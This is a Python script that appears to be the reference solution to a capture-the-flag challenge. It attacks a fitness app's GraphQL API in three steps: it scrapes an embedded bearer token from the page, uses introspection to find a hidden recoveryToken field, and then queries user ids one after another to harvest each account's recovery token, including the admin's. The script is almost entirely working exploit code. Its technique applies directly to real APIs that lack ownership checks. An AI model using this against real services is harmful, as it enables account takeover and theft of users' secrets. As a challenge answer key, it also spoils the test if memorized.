#!/usr/bin/env python3
"""
Reference solver for PulseFit - GraphQL abuse (introspection + broken object auth).
Usage: python3 solve.py http://HOST:8005
"""
import re
import sys

import requests

BASE = (sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:8005").rstrip("/")
s = requests.Session()

# 1. grab the demo bearer token the dashboard embeds (seen in page source / network)
token = re.search(r'pf_demo_[a-f0-9]+', s.get(BASE + "/").text).group(0)
H = {"Authorization": "Bearer " + token, "Content-Type": "application/json"}


def gql(q):
    return s.post(BASE + "/graphql", json={"query": q}, headers=H).json().get("data", {})


# 2. introspect: list queries and the User type's fields (UI only used a subset)
intro = gql("{ __schema{ queryType{ fields{ name } } } __type(name:\"User\"){ fields{ name } } }")
queries = [f["name"] for f in intro["__schema"]["queryType"]["fields"]]
fields = [f["name"] for f in intro["__type"]["fields"]]
print("queries:", queries)
print("User fields:", fields, "<- recoveryToken is never used by the UI")

# 3. abuse user(id) with no ownership check; sweep ids for the admin's token
for uid in range(1, 12):
    u = gql('{ user(id:"%d"){ username role recoveryToken } }' % uid).get("user")
    if u and u.get("recoveryToken", "").startswith("flag{"):
        print(f"\n[{u['role']}] {u['username']} -> {u['recoveryToken']}")
        break
